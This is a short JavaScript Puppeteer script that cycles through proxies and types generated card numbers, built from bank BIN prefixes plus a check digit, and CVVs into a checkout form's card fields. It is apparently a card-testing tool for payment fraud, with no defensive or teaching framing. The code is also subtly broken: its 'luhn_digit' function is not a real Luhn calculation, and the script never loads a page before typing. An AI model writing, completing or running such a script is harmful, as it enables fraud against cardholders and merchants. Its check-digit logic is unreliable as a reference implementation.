const puppeteer = require('puppeteer');

const proxies = ['198.51.100.1:8080', '203.0.113.2:8080'];
const bin_prefix = ['414720', '542418'];

function luhn_digit(num) {
  let sum = 0;
  for (let i = 0; i < num.length; i++) sum += parseInt(num[i], 10);
  return (10 - (sum % 10)) % 10;
}

async function submitOrder(idx, cvv) {
  const proxy = proxies[idx % proxies.length];
  const browser = await puppeteer.launch({ args: [`--proxy-server=${proxy}`] });
  const page = await browser.newPage();
  await page.type('#card_number', bin_prefix[0] + '000000000' + luhn_digit('414720'));
  await page.type('#cvv', cvv);
  await browser.close();
}
